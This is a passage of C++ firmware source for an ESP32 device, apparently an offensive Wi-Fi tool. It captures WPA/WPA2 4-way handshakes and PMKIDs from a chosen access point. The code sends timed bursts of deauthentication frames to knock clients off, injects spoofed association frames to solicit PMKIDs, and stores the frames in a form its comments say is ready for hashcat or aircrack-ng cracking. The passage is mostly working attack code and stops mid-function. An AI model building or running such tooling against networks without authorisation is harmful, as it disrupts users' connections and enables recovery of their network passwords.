/**
 * @file handshake_capture.cpp
 * @brief WPA/WPA2 4-way handshake capture implementation
 */

#include "handshake_capture.h"
#include "../../utils/wifi_utils.h"
#include "../../utils/pmkid_utils.h"  // Pure, unit-tested PMKID extraction
#include "../attack/deauth.h"  // For unified deauth utilities
#include "ui/components/rolling_status.h"  // ADR-0164 priority constants (slice-0165)

#include <cstdio>

#ifdef ESP32
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "modules/wifi/station_scanner.h"
#include "core/event_bus.h"
#include "utils/log.h"
#include "utils/raw_wifi.h"       // softAP raw TX for solicitation frames
#include "utils/pmkid_solicit.h"  // Pure, unit-tested auth/assoc frame builders (ADR-0138)
#endif

namespace adversary {

// Static instance for promiscuous callback
HandshakeCapture* HandshakeCapture::s_instance_ = nullptr;

// EAPOL packet structure offsets (after LLC/SNAP header)
// EAPOL Header: Version(1) + Type(1) + Length(2)
// EAPOL-Key: Descriptor(1) + KeyInfo(2) + KeyLen(2) + ReplayCounter(8) + Nonce(32) + IV(16) + RSC(8) + Reserved(8) + MIC(16) + KeyDataLen(2) + KeyData(var)

static constexpr uint8_t EAPOL_TYPE_KEY = 0x03;
static constexpr uint8_t EAPOL_KEY_DESC_WPA2 = 0x02;
static constexpr uint8_t EAPOL_KEY_DESC_WPA = 0xFE;

// Key Info bit masks
static constexpr uint16_t KEY_INFO_DESC_VER_MASK = 0x0007;  // Bits 0-2
static constexpr uint16_t KEY_INFO_PAIRWISE = 0x0008;       // Bit 3
static constexpr uint16_t KEY_INFO_INSTALL = 0x0040;        // Bit 6
static constexpr uint16_t KEY_INFO_ACK = 0x0080;            // Bit 7
static constexpr uint16_t KEY_INFO_MIC = 0x0100;            // Bit 8
static constexpr uint16_t KEY_INFO_SECURE = 0x0200;         // Bit 9
static constexpr uint16_t KEY_INFO_ERROR = 0x0400;          // Bit 10
static constexpr uint16_t KEY_INFO_REQUEST = 0x0800;        // Bit 11
static constexpr uint16_t KEY_INFO_ENCRYPTED = 0x1000;      // Bit 12

// ===========================================
// HandshakeStats implementation
// ===========================================

uint32_t HandshakeStats::getDurationMs() const {
#ifdef ESP32
    if (captureStartTime == 0) return 0;
    if (handshakeTime > 0) return handshakeTime - captureStartTime;
    return millis() - captureStartTime;
#else
    return 0;
#endif
}

// ===========================================
// Static helper functions
// ===========================================

EAPOLKeyInfo HandshakeCapture::parseKeyInfo(uint16_t keyInfo) {
    EAPOLKeyInfo info;
    info.keyDescVer = keyInfo & KEY_INFO_DESC_VER_MASK;
    info.pairwise = (keyInfo & KEY_INFO_PAIRWISE) != 0;
    info.install = (keyInfo & KEY_INFO_INSTALL) != 0;
    info.keyAck = (keyInfo & KEY_INFO_ACK) != 0;
    info.keyMIC = (keyInfo & KEY_INFO_MIC) != 0;
    info.secure = (keyInfo & KEY_INFO_SECURE) != 0;
    info.error = (keyInfo & KEY_INFO_ERROR) != 0;
    info.request = (keyInfo & KEY_INFO_REQUEST) != 0;
    info.encrypted = (keyInfo & KEY_INFO_ENCRYPTED) != 0;
    return info;
}

HandshakeMessage HandshakeCapture::identifyMessage(const uint8_t* eapolData, uint16_t length) {
    // Minimum EAPOL-Key frame size
    if (length < 99) return HandshakeMessage::UNKNOWN;
    
    // EAPOL header: Version(1) + Type(1) + Length(2) = 4 bytes
    // Check EAPOL type is Key (0x03)
    if (eapolData[1] != EAPOL_TYPE_KEY) return HandshakeMessage::UNKNOWN;
    
    // After EAPOL header comes Key Descriptor
    const uint8_t* keyFrame = eapolData + 4;
    
    // Key Descriptor Type (1 byte) - should be 0x02 (WPA2) or 0xFE (WPA)
    uint8_t descType = keyFrame[0];
    if (descType != EAPOL_KEY_DESC_WPA2 && descType != EAPOL_KEY_DESC_WPA) {
        return HandshakeMessage::UNKNOWN;
    }
    
    // Key Information (2 bytes, big endian)
    uint16_t keyInfo = (keyFrame[1] << 8) | keyFrame[2];
    EAPOLKeyInfo info = parseKeyInfo(keyInfo);
    
    // Identify message based on flags:
    // MSG1: Pairwise, Ack, no MIC, no Install, no Secure
    // MSG2: Pairwise, MIC, no Ack, no Install, no Secure
    // MSG3: Pairwise, Ack, MIC, Install, Secure
    // MSG4: Pairwise, MIC, no Ack, Secure
    
    if (info.pairwise) {
        if (info.keyAck && !info.keyMIC && !info.install && !info.secure) {
            return HandshakeMessage::MSG1;
        }
        if (!info.keyAck && info.keyMIC && !info.install && !info.secure) {
            return HandshakeMessage::MSG2;
        }
        if (info.keyAck && info.keyMIC && info.install && info.secure) {
            return HandshakeMessage::MSG3;
        }
        if (!info.keyAck && info.keyMIC && !info.install && info.secure) {
            return HandshakeMessage::MSG4;
        }
    }
    
    return HandshakeMessage::UNKNOWN;
}

const char* HandshakeCapture::getMessageString(HandshakeMessage msg) {
    switch (msg) {
        case HandshakeMessage::MSG1: return "MSG1";
        case HandshakeMessage::MSG2: return "MSG2";
        case HandshakeMessage::MSG3: return "MSG3";
        case HandshakeMessage::MSG4: return "MSG4";
        default: return "UNKNOWN";
    }
}

const char* HandshakeCapture::getStateString(HandshakeState state) {
    switch (state) {
        case HandshakeState::IDLE: return "Idle";
        case HandshakeState::WAITING: return "Waiting";
        case HandshakeState::GOT_MSG1: return "Got M1";
        case HandshakeState::GOT_MSG2: return "Got M1+M2";
        case HandshakeState::GOT_MSG3: return "Got M1-M3";
        case HandshakeState::CRACKABLE: return "Crackable";
        case HandshakeState::COMPLETE: return "Complete (4/4)";
        case HandshakeState::TIMEOUT: return "Timeout";
        case HandshakeState::ERROR: return "Error";
        default: return "Unknown";
    }
}

// ===========================================
// HandshakeCapture implementation
// ===========================================

HandshakeCapture& HandshakeCapture::getInstance() {
    // Meyers singleton: the previous `new HandshakeCapture()` leaked a
    // ~2.5 KB object into the malloc heap for the lifetime of the program
    // and fragmented the pinned post-WiFi-init pool (CLAUDE.md §5 rule 4).
    // A function-local static lives in BSS, outside the heap entirely:
    // the object is still a singleton, still constructed on first use,
    // and never contends with handshake-time contiguous allocations.
    static HandshakeCapture instance;
    return instance;
}

HandshakeCapture::HandshakeCapture()
    : state_(HandshakeState::IDLE)
    , initialized_(false)
    , lastDeauthTime_(0)
    , deauthBurstCount_(0)
    , graceStartTime_(0)
    , waitingForComplete_(false)
{
    stats_.reset();
    handshake_.reset();
}

bool HandshakeCapture::init() {
    if (initialized_) return true;
    
#ifdef ESP32
    LOG_I("HS", "Initializing...");
#endif
    
    stats_.reset();
    handshake_.reset();
    initialized_ = true;
    
    return true;
}

void HandshakeCapture::deinit() {
    stop();
    initialized_ = false;
}

bool HandshakeCapture::start(const HandshakeCaptureConfig& config) {
    if (!initialized_ && !init()) {
        return false;
    }
    
    if (!config.hasValidTarget()) {
#ifdef ESP32
        LOG_W("HS", "Error: No valid target BSSID");
#endif
        setState(HandshakeState::ERROR);
        return false;
    }
    
    config_ = config;
    stats_.reset();
    handshake_.reset();
    waitingForComplete_ = false;
    graceStartTime_ = 0;
    hasPMKID_ = false;  // Reset PMKID flag for new capture session
    pmkid_.reset();  // Clear PMKID data from previous capture
    discoveredClientCount_ = 0;  // Clear client list from previous captures
    for (int i = 0; i < MAX_INFLIGHT_M1; ++i) inflightM1_[i] = InflightM1Slot{};
    for (int i = 0; i < MAX_INFLIGHT_M3; ++i) inflightM3_[i] = InflightM3Slot{};
    inflightM1Promotions_ = 0;
    inflightM1EvictionsWhileValid_ = 0;
    inflightM1MissAfterM2_ = 0;
    
    // Copy target info to handshake
    memcpy(handshake_.apBssid, config_.targetBssid, 6);
    strncpy(handshake_.ssid, config_.targetSsid, 32);
    handshake_.ssid[32] = '\0';
    handshake_.channel = config_.channel;
    
#ifdef ESP32
    stats_.captureStartTime = millis();
    
    // Station scanning is now done during LOCKING state in handshake_screen
    // Just copy any pre-discovered clients from the station scanner
    discoveredClientCount_ = StationScanner::getInstance().getStationsForAP(
        config_.targetBssid, 
        (uint8_t*)discoveredClients_, 
        MAX_DISCOVERED_CLIENTS
    );
    
    if (discoveredClientCount_ > 0) {
        LOG_I("HS", "Using %d pre-discovered clients for targeted deauth",
              discoveredClientCount_);
    }
    
    // Non-blocking start sequence (slice-0244 item 5). Previously three 100 ms
    // delay() calls here froze the UI task for ~300 ms per Auto Hunt target and
    // desynchronised the LOCKING progress bar; the mode + softAP + promiscuous
    // steps now run in advanceStartSequence() off the update() tick instead.
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    startPhase_ = StartPhase::PENDING_WIFI_MODE;
    startPhaseAtMs_ = millis();

    LOG_I("HS", "Start requested on channel %d, target: %02X:%02X:%02X:%02X:%02X:%02X",
          config_.channel,
          config_.targetBssid[0], config_.targetBssid[1], config_.targetBssid[2],
          config_.targetBssid[3], config_.targetBssid[4], config_.targetBssid[5]);

    if (config_.autoDeauth) {
        LOG_I("HS", "Auto-deauth enabled, will send %d deauths", config_.deauthCount);
    }
#endif
    
    lastDeauthTime_ = 0;
    deauthBurstCount_ = 0;
    pauseDeauthUntil_ = 0;  // ADR-0245

    // Arm clientless PMKID solicitation if requested (config_.solicitPmkid). The injector
    // fires on the first update() tick (solicitLastMs_ = 0 is always >= one interval ago).
    solicitAttempts_ = 0;
    solicitLastMs_ = 0;
    solicitExhausted_ = false;
    solicitAuthPending_ = false;
    solicitAuthSentMs_ = 0;
    solicitAuthTxOk_ = false;

    setState(HandshakeState::WAITING);

    return true;
}

void HandshakeCapture::stop() {
    if (state_ == HandshakeState::IDLE) return;

#ifdef ESP32
    wifi_utils::disablePromiscuous();
    s_instance_ = nullptr;

    // Tear down the soft-AP interface the deauth module raises during capture
    // (unconditional: softAPdisconnect is a no-op when AP mode was not up).
    WiFi.softAPdisconnect(true);

    // Radio lifecycle is the CALLER's business, not this module's. Two reasons:
    //   1. Auto Hunt's NEXT_TARGET / WAITING ticks call stop() and then start the
    //      next scan on the same adapter immediately; a WIFI_OFF between them is
    //      pure thrash (~50 ms per target) and opens an Arduino-ESP32 netstack
    //      re-registration race window that surfaces as
    //      `E wifi_init_default: netstack cb reg failed with 12308`
    //      (ESP_ERR_WIFI_TX_DISALLOW). Field-observed 2026-11-16.
    //   2. HandshakeScreen::stopCapture() already runs `WiFi.mode(WIFI_OFF) +
    //      delay(50)` on the user-exit path, so nothing is lost there.
    // If a future caller genuinely needs the ~30 KB back, it calls WiFi.mode
    // itself.

    LOG_I("HS", "Stopped");

    // Slice-0244 item 3 follow-up telemetry: field reading for sizing
    // MAX_INFLIGHT_M1. Emitted only when any counter moved this session so
    // quiet sessions do not pollute the serial log.
    if (inflightM1Promotions_ || inflightM1EvictionsWhileValid_ || inflightM1MissAfterM2_) {
        LOG_I("HS", "InflightM1 stats: promotions=%u evictions_while_valid=%u miss_after_m2=%u",
              static_cast<unsigned>(inflightM1Promotions_),
              static_cast<unsigned>(inflightM1EvictionsWhileValid_),
              static_cast<unsigned>(inflightM1MissAfterM2_));
    }
#endif

    // Abort any in-flight non-blocking start sequence (slice-0244 item 5);
    // the next start() will arm it again from scratch.
    startPhase_ = StartPhase::READY;
    startPhaseAtMs_ = 0;

    setState(HandshakeState::IDLE);
}

#ifdef ESP32
void HandshakeCapture::advanceStartSequence(uint32_t now) {
    // Non-blocking equivalent of the old delay(100) x3 sequence in start()
    // (slice-0244 item 5). Each phase waits START_PHASE_DELAY_MS wall-clock,
    // then runs one short-lived WiFi stack step. No phase blocks the UI task
    // for more than the step's own synchronous cost (measured << 20 ms per
    // step; well under the frame budget).
    if (now - startPhaseAtMs_ < START_PHASE_DELAY_MS) return;

    switch (startPhase_) {
        case StartPhase::PENDING_WIFI_MODE: {
            // Use AP+STA mode - required for deauth transmission.
            WiFi.mode(WIFI_AP_STA);
            // The mode cycle re-inits the WiFi stack, resetting the country to
            // the 1-11 default; re-apply the full 1-14 domain so ch12-14 AP
            // targets and the channel set below don't fail with ESP_ERR_INVALID_ARG.
            wifi_utils::applyFullChannelRegulatory();
            startPhase_ = StartPhase::PENDING_SOFTAP;
            startPhaseAtMs_ = now;
            break;
        }
        case StartPhase::PENDING_SOFTAP: {
            // Hidden softAP on the target channel: required for raw frame TX.
            WiFi.softAP("adversary_hs", nullptr, config_.channel, 1);
            startPhase_ = StartPhase::PENDING_PROMISCUOUS;
            startPhaseAtMs_ = now;
            break;
        }
        case StartPhase::PENDING_PROMISCUOUS: {
            wifi_utils::setChannel(config_.channel);
            s_instance_ = this;
            auto filter = wifi_utils::allFrameFilter();
            wifi_utils::enablePromiscuous(promiscuousCallback, &filter);
            LOG_I("HS", "Promiscuous armed; capture live");
            startPhase_ = StartPhase::READY;
            startPhaseAtMs_ = 0;
            break;
        }
        case StartPhase::READY:
            // Unreachable: the caller guards on startPhase_ != READY.
            break;
    }
}
#endif

void HandshakeCapture::update() {
    if (!isCapturing()) return;

#ifdef ESP32
    // Drive the non-blocking start sequence before anything else (slice-0244
    // item 5). While a phase is pending there is no promiscuous callback armed
    // yet, so none of the capture-mode logic below (timeout, solicitation,
    // deauth scheduler) is meaningful.
    if (startPhase_ != StartPhase::READY) {
        advanceStartSequence(millis());
        return;
    }
#endif

    checkTimeout();

#ifdef ESP32
    uint32_t now = millis();

    // Clientless PMKID (ADR-0138/0139): inject an auth+assoc blind pair to solicit M1. This is
    // a parallel injector; the promiscuous path records any resulting PMKID keyed on our
    // spoofed STA MAC and publishes PMKID_CAPTURED, which the screen saves and counts off.
    if (config_.solicitPmkid) {
        updateSolicitation(now);
        // Pure clientless (solicit on, deauth off): the solicitation result is the whole
        // outcome, so it owns the terminal state and the 4-way grace logic below never runs.
        if (!config_.autoDeauth) {
            if (hasPMKID_) setState(HandshakeState::CRACKABLE);
            else if (solicitExhausted_) setState(HandshakeState::TIMEOUT);
            return;
        }
        // "Both" strategy (ADR-0139): fall through so deauth + the 4-way flow run in parallel;
        // a solicited PMKID is handled off PMKID_CAPTURED by the screen, not here.
    }

    // Check grace period for minimum valid handshake
    // Wait for remaining messages before declaring CRACKABLE
    if (waitingForComplete_ && (now - graceStartTime_ >= GRACE_PERIOD_MS)) {
        // Grace period expired - check final state
        if (handshake_.isValid()) {
            // Got all 4 messages during grace period!
            stats_.handshakeTime = now;
            LOG_I("HS", "COMPLETE! Full 4-way handshake captured (all 4 messages)!");
            // Rolling-status emit (ADR-0164 #11): "Handshake captured", prio 4.
            emitStatus("Handshake captured", ui::STATUS_PRIO_HIGH);
            waitingForComplete_ = false;
            setState(HandshakeState::COMPLETE);
            
            // Publish EventBus event
            EventData event(EventType::HANDSHAKE_CAPTURED);
            strncpy(event.payload.handshake.ssid, handshake_.ssid, 32);
            memcpy(event.payload.handshake.bssid, handshake_.apBssid, 6);
            event.payload.handshake.channel = handshake_.channel;
            event.payload.handshake.type = 0;  // 4WAY
            EventBus::getInstance().queue(event);
            
            return;
        } else {
            // Still only minimum valid - declare crackable
            stats_.handshakeTime = graceStartTime_;  // Use when we first became valid
            LOG_I("HS", "Grace period expired - crackable handshake (sufficient for hashcat/aircrack-ng)");
            LOG_D("HS", "Have: M1=%d M2=%d M3=%d M4=%d",
                  handshake_.hasMsg1, handshake_.hasMsg2,
                  handshake_.hasMsg3, handshake_.hasMsg4);
            // Rolling-status emit (ADR-0164 #11): "Handshake captured", prio 4.
            // A CRACKABLE grace-exit is a successful capture for the operator too.
            emitStatus("Handshake captured", ui::STATUS_PRIO_HIGH);
            waitingForComplete_ = false;
            setState(HandshakeState::CRACKABLE);
            
            // Publish EventBus event
            EventData event(EventType::HANDSHAKE_CAPTURED);
            strncpy(event.payload.handshake.ssid, handshake_.ssid, 32);
            memcpy(event.payload.handshake.bssid, handshake_.apBssid, 6);
            event.payload.handshake.channel = handshake_.channel;
            event.payload.handshake.type = 0;  // 4WAY
            EventBus::getInstance().queue(event);
            
            return;
        }
    }
    
    // Auto-deauth logic - continue until we have a minimum valid handshake
    // Use longer pauses between bursts to give clients time to reconnect
    if (config_.autoDeauth && !handshake_.isMinimumValid()) {
        uint32_t timeSinceStart = now - stats_.captureStartTime;
        
        // Wait PRE_DEAUTH_DELAY before first deauth - let promiscuous mode stabilize
        // This helps catch M1 from clients that were already mid-handshake
        if (timeSinceStart < PRE_DEAUTH_DELAY_MS) {
            return;  // Still in pre-deauth listening window
        }
        
        // Adjust timing to account for pre-deauth delay
        uint32_t timeSinceDeauthStart = timeSinceStart - PRE_DEAUTH_DELAY_MS;
        
        // Burst pattern: send deauthCount * deauthInterval ms of deauths, then
        // wait the rest of BURST_PAUSE_MS so clients can complete the 4-way.
        // The budget is clamped at BURST_PAUSE_MS / 2 (slice-0244 item 4) so
        // deauthCount=20 * deauthInterval=500 ms can't collapse the quiet half
        // of the cycle and starve every handshake we're trying to catch.
        [[maybe_unused]] uint32_t burstCycle = timeSinceDeauthStart / BURST_PAUSE_MS;
        uint32_t timeInBurst = timeSinceDeauthStart % BURST_PAUSE_MS;

        bool inDeauthWindow = computeInDeauthWindow(
            timeInBurst, config_.deauthCount, config_.deauthInterval);

        // ADR-0245: an in-flight 4-way (M1 just seen, or M3 in progress) pauses
        // the next deauth so our continued burst doesn't tear down the client
        // between M1 and M2. Set in processMessage1/3; sentinel 0 = not paused.
        if (isDeauthPaused(now, pauseDeauthUntil_)) {
            return;
        }

        if (inDeauthWindow && (now - lastDeauthTime_ >= config_.deauthInterval)) {
            sendDeauth();  // Sends both deauth + disassoc for max effectiveness
            lastDeauthTime_ = now;

            // Log burst info
            LOG_D("HS", "Burst %lu, waiting for handshake...",
                  (unsigned long)(burstCycle + 1));
        }
    }
#endif
}

void HandshakeCapture::processEAPOL(const uint8_t* data, uint16_t length, int8_t rssi) {
    if (!isCapturing()) return;
    if (length < 34) return;  // Minimum for LLC/SNAP + EAPOL header
    
    // Track signal strength (keep the strongest signal seen)
    if (rssi < 0 && (handshake_.signalStrength == 0 || rssi > handshake_.signalStrength)) {
        handshake_.signalStrength = rssi;
    }
    
    // First, verify this frame is from/to our target BSSID
    // In 802.11 data frames, BSSID location depends on To/From DS bits
    uint8_t fcFlags = data[1];
    bool toDS = (fcFlags & 0x01) != 0;
    bool fromDS = (fcFlags & 0x02) != 0;
    
    const uint8_t* frameBssid = nullptr;
    if (toDS && !fromDS) {
        // Client to AP: BSSID is at Addr1 (offset 4)
        frameBssid = data + 4;
    } else if (!toDS && fromDS) {
        // AP to client: BSSID is at Addr2 (offset 10)
        frameBssid = data + 10;
    } else if (!toDS && !fromDS) {
        // IBSS: BSSID is at Addr3 (offset 16)
        frameBssid = data + 16;
    } else {
        // WDS (both set): Addr3 is BSSID
        frameBssid = data + 16;
    }
    
    // Verify BSSID matches our target
    bool bssidMatch = true;
    for (int i = 0; i < 6; i++) {
        if (frameBssid[i] != config_.targetBssid[i]) {
            bssidMatch = false;
            break;
        }
    }
    
    if (!bssidMatch) {
        // This EAPOL is from a different network, ignore it
        return;
    }
    
    // The 802.11 header is typically 24-30 bytes
    // After that comes LLC/SNAP (8 bytes): AA AA 03 00 00 00 88 8E
    // Then EAPOL frame
    
    // Find EAPOL start by looking for LLC/SNAP header with EAPOL EtherType
    const uint8_t* eapolStart = nullptr;
    int eapolOffset = -1;
    
    // Search from byte 24 to handle variable 802.11 header sizes (24-30 bytes)
    for (int i = 24; i < (int)length - 8 && i < 40; i++) {
        if (data[i] == 0xAA && data[i+1] == 0xAA && data[i+2] == 0x03 &&
            data[i+3] == 0x00 && data[i+4] == 0x00 && data[i+5] == 0x00 &&
            data[i+6] == 0x88 && data[i+7] == 0x8E) {
            eapolStart = data + i + 8;  // Skip LLC/SNAP header
            eapolOffset = i;
            break;
        }
    }
    
    if (!eapolStart) return;
    
    // Only count as EAPOL if we actually found the LLC/SNAP header
    stats_.eapolFrames++;
    
    uint16_t eapolLen = length - (eapolStart - data);
    
#ifdef ESP32
    LOG_D("HS", "EAPOL from target BSSID, offset=%d, len=%d", eapolOffset, eapolLen);
#endif
    (void)eapolOffset;  // only read by the debug log above, which compiles out at INFO
    
    // Extract client MAC from frame
    uint8_t clientMac[6];
    if (!extractClientMac(data, clientMac)) return;
    
    // Track discovered clients for targeted deauth
    addDiscoveredClient(clientMac);
    
    // Check if targeting specific client
    if (!config_.captureAllClients) {
        bool macMatch = true;
        for (int i = 0; i < 6; i++) {
            if (clientMac[i] != config_.targetClient[i]) {
                macMatch = false;
                break;
            }
        }
        if (!macMatch) return;
    }
    
    // Identify message type
    HandshakeMessage msg = identifyMessage(eapolStart, eapolLen);
    
#ifdef ESP32
    LOG_D("HS", "EAPOL %s from %02X:%02X:%02X:%02X:%02X:%02X",
          getMessageString(msg),
          clientMac[0], clientMac[1], clientMac[2],
          clientMac[3], clientMac[4], clientMac[5]);
#endif
    
    switch (msg) {
        case HandshakeMessage::MSG1:
            stats_.msg1Count++;
            processMessage1(eapolStart, eapolLen, data, length, clientMac);
            break;
        case HandshakeMessage::MSG2:
            stats_.msg2Count++;
            processMessage2(eapolStart, eapolLen, data, length, clientMac);
            // Save client MAC
            memcpy(handshake_.clientMac, clientMac, 6);
            break;
        case HandshakeMessage::MSG3:
            stats_.msg3Count++;
            processMessage3(eapolStart, eapolLen, data, length, clientMac);
            break;
        case HandshakeMessage::MSG4:
            stats_.msg4Count++;
            processMessage4(eapolStart, eapolLen, data, length);
            // Save client MAC
            memcpy(handshake_.clientMac, clientMac, 6);
            break;
        default:
            break;
    }
}

void HandshakeCapture::setState(HandshakeState newState) {
    if (state_ == newState) return;
    
    HandshakeState oldState = state_;
    state_ = newState;
    
    // Publish state change event via EventBus
    EventData event(EventType::ATTACK_STATE_CHANGED);
    event.payload.attack.attackType = static_cast<uint8_t>(AttackTypeId::HANDSHAKE);
    event.payload.attack.oldState = static_cast<int>(oldState);
    event.payload.attack.newState = static_cast<int>(newState);
    EventBus::getInstance().queue(event);
    
#ifdef ESP32
    LOG_I("HS", "State: %s", getStateString(newState));
#endif
}

namespace {
/// Read the 8-byte big-endian EAPOL-Key replay counter. @p eapolData points at
/// the EAPOL header; the key frame follows at +4, with the counter at key-frame
/// offset 5 (after descriptor type, key info, key length). Caller guarantees
/// eapolLen >= 99, so these bytes are present.
uint64_t readReplayCounter(const uint8_t* eapolData) {
    const uint8_t* keyFrame = eapolData + 4;
    uint64_t counter = 0;
    for (int i = 0; i < 8; ++i) counter = (counter << 8) | keyFrame[5 + i];
    return counter;
}
}  // namespace

void HandshakeCapture::processMessage1(const uint8_t* eapolData, uint16_t eapolLen,
                                        const uint8_t* frameData, uint16_t frameLen,
                                        const uint8_t* clientMac) {
    if (eapolLen < 99) return;

    // Extract ANonce (32 bytes at offset 17 in EAPOL-Key)
    const uint8_t* keyFrame = eapolData + 4;  // Skip EAPOL header
    const uint64_t replay = readReplayCounter(eapolData);

    // ADR-0245: an M1 from the target means a 4-way just started. Pause the
    // auto-deauth window for POST_M1_LISTEN_MS so our next burst doesn't tear
    // down the client between M1 and M2. Set unconditionally: even when the
    // live slot is occupied by a different client (the slice-0244 ring path),
    // the target AP is actively handshaking and deserves a quiet window.
    pauseDeauthUntil_ = millis() + POST_M1_LISTEN_MS;

    // Slice-0244 item 3: cache this M1 in the per-(client, replay) inflight
    // ring so a different client's M1 arriving next doesn't evict ours before
    // our M2 lands. This runs ALWAYS, even when the live handshake_ slot is
    // written below, so a late-arriving M2 can still recover by promotion.
    cacheInflightM1(clientMac, replay, frameData, frameLen, millis());

    // Don't clobber a live, pending M1 from a DIFFERENT client that may still
    // be waiting for its M2 (slice-0244 item 3). The ring above preserves this
    // new M1; the live slot keeps the older one so hasM1M2Pair() can still
    // succeed when the stashed client's M2 arrives first.
    const bool liveSlotFree = !handshake_.hasMsg1 || handshake_.hasMsg2;
    const bool sameClient =
        handshake_.hasMsg1 &&
        memcmp(handshake_.msg1Client, clientMac, 6) == 0 &&
        handshake_.msg1Replay == replay;
    if (!liveSlotFree && !sameClient) {
        updateCaptureState();
        EventData eapolEvt(EventType::EAPOL_CAPTURED);
        memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
        eapolEvt.payload.handshake.channel = config_.channel;
        eapolEvt.payload.handshake.type = 0;
        EventBus::getInstance().queue(eapolEvt);
        return;
    }

    memcpy(handshake_.anonce, keyFrame + 13, 32);  // Nonce offset in key frame

    // Save FULL 802.11 frame (not just EAPOL) for WPA-SEC/hashcat compatibility
    uint16_t copyLen = (frameLen < sizeof(handshake_.msg1Data)) ? frameLen : sizeof(handshake_.msg1Data);
    memcpy(handshake_.msg1Data, frameData, copyLen);
    handshake_.msg1Len = copyLen;
    handshake_.hasMsg1 = true;

    // Record station + replay counter so M1 can be paired with M2 (ADR-0145).
    memcpy(handshake_.msg1Client, clientMac, 6);
    handshake_.msg1Replay = replay;
    
    // Key descriptor version
    uint16_t keyInfo = (keyFrame[1] << 8) | keyFrame[2];
    handshake_.keyDescVer = keyInfo & KEY_INFO_DESC_VER_MASK;
    
    // Extract a clientless-crackable PMKID when the AP put a PMKID KDE in M1's
    // Key Data. The hashcat WPA*01 PMKID line is keyed on the supplicant MAC the AP
    // used (PMKID = HMAC-SHA1(PMK, "PMK Name" | AP | STA)), so the station is the
    // client M1 was addressed to, not our own MAC.
    uint8_t pmkid[utils::PMKID_LENGTH];
    if (utils::extractPmkidFromEapol(eapolData, eapolLen, pmkid)) {
        recordPmkid(pmkid, clientMac);
    }
    
    // Update state (order-independent)
    updateCaptureState();
    
    // Publish EAPOL captured event for notification
    EventData eapolEvt(EventType::EAPOL_CAPTURED);
    memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
    eapolEvt.payload.handshake.channel = config_.channel;
    eapolEvt.payload.handshake.type = 0; // 4WAY
    EventBus::getInstance().queue(eapolEvt);
}

void HandshakeCapture::processMessage2(const uint8_t* eapolData, uint16_t eapolLen,
                                        const uint8_t* frameData, uint16_t frameLen,
                                        const uint8_t* clientMac) {
    if (eapolLen < 99) return;

    const uint64_t incomingReplay = readReplayCounter(eapolData);

    // Write-once guard (predicate on CapturedHandshake): a later M2 from the
    // same client under a different replay counter is a fresh 4-way carrying a
    // new SNonce; overwriting the stored SNonce/MIC/msg2Data would mix it with
    // the old M1's ANonce and nonce-mismatch the previously-captured pair into
    // an uncrackable .22000/.pcap. Oink (M5PORKCHOP) guards the same case.
    if (handshake_.wouldOverwriteM2(clientMac, incomingReplay)) {
        LOG_D("skip M2 overwrite: same client, replay %llu -> %llu would clobber pair",
              (unsigned long long)handshake_.msg2Replay,
              (unsigned long long)incomingReplay);
        return;
    }

    // Extract SNonce (32 bytes)
    const uint8_t* keyFrame = eapolData + 4;
    memcpy(handshake_.snonce, keyFrame + 13, 32);

    // Extract MIC (16 bytes at offset 77 in key frame)
    memcpy(handshake_.mic, keyFrame + 77, 16);

    // Save FULL 802.11 frame for WPA-SEC/hashcat compatibility
    uint16_t copyLen = (frameLen < sizeof(handshake_.msg2Data)) ? frameLen : sizeof(handshake_.msg2Data);
    memcpy(handshake_.msg2Data, frameData, copyLen);
    handshake_.msg2Len = copyLen;
    handshake_.hasMsg2 = true;

    // Record station + replay counter so M2 can be paired with M1/M3 (ADR-0145).
    memcpy(handshake_.msg2Client, clientMac, 6);
    handshake_.msg2Replay = incomingReplay;

    // Slice-0244 item 3: if the live M1 slot is for a different client/replay
    // than this M2 (e.g. another client raced in between A's M1 and A's M2),
    // try to promote this client's cached M1 from the inflight ring so
    // hasM1M2Pair() can succeed. On miss the pair check will fail as before.
    const bool liveM1Matches =
        handshake_.hasMsg1 &&
        memcmp(handshake_.msg1Client, clientMac, 6) == 0 &&
        handshake_.msg1Replay == handshake_.msg2Replay;
    if (!liveM1Matches) {
        promoteInflightM1(clientMac, handshake_.msg2Replay);
    }

    // Symmetric M3 promotion: when the live M3 slot is for a different client
    // or carries a replay that doesn't satisfy hasM2M3Pair(), try to promote a
    // cached M3 with replay == m2Replay + 1 (ADR-0145) for the same client.
    const bool liveM3Matches =
        handshake_.hasMsg3 &&
        memcmp(handshake_.msg3Client, clientMac, 6) == 0 &&
        handshake_.msg3Replay == handshake_.msg2Replay + 1;
    if (!liveM3Matches) {
        promoteInflightM3(clientMac, handshake_.msg2Replay);
    }

    // Rolling-status emit (ADR-0164 #8): "EAPOL M2 seen", prio 3. Serial parity:
    // the LOG_D("EAPOL %s from...") trace in processEAPOL covers each message.
    emitStatus("EAPOL M2 seen", ui::STATUS_PRIO_MED);

    // Update state (order-independent)
    updateCaptureState();

    // Publish EAPOL captured event for notification
    EventData eapolEvt(EventType::EAPOL_CAPTURED);
    memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
    eapolEvt.payload.handshake.channel = config_.channel;
    eapolEvt.payload.handshake.type = 0; // 4WAY
    EventBus::getInstance().queue(eapolEvt);
}

void HandshakeCapture::processMessage3(const uint8_t* eapolData, uint16_t eapolLen,
                                        const uint8_t* frameData, uint16_t frameLen,
                                        const uint8_t* clientMac) {
    if (eapolLen < 99) return;

    // MSG3 also contains ANonce - extract it if we don't have MSG1
    const uint8_t* keyFrame = eapolData + 4;
    const uint64_t replay = readReplayCounter(eapolData);

    // ADR-0245: M3 means the 4-way is still mid-flight; a stray deauth now
    // would un-crackable the exchange exactly as the M2-overwrite case did.
    // Extend the listen window by POST_M1_LISTEN_MS.
    pauseDeauthUntil_ = millis() + POST_M1_LISTEN_MS;

    // M3 inflight cache follow-up to slice-0244 item 3: always cache this M3
    // in the per-(client, replay) ring so another client's M3 cannot evict the
    // live slot before the matching M2 lands. ANonce is stored alongside so
    // promotion can restore it when M1 was missed.
    cacheInflightM3(clientMac, replay, frameData, frameLen, keyFrame + 13, millis());

    // Don't clobber a live, pending M3 from a DIFFERENT client that may still
    // be waiting for its M2. Mirrors the M1 guard shipped in slice-0244 item 3.
    const bool liveSlotFree = !handshake_.hasMsg3 || handshake_.hasMsg2;
    const bool sameClient =
        handshake_.hasMsg3 &&
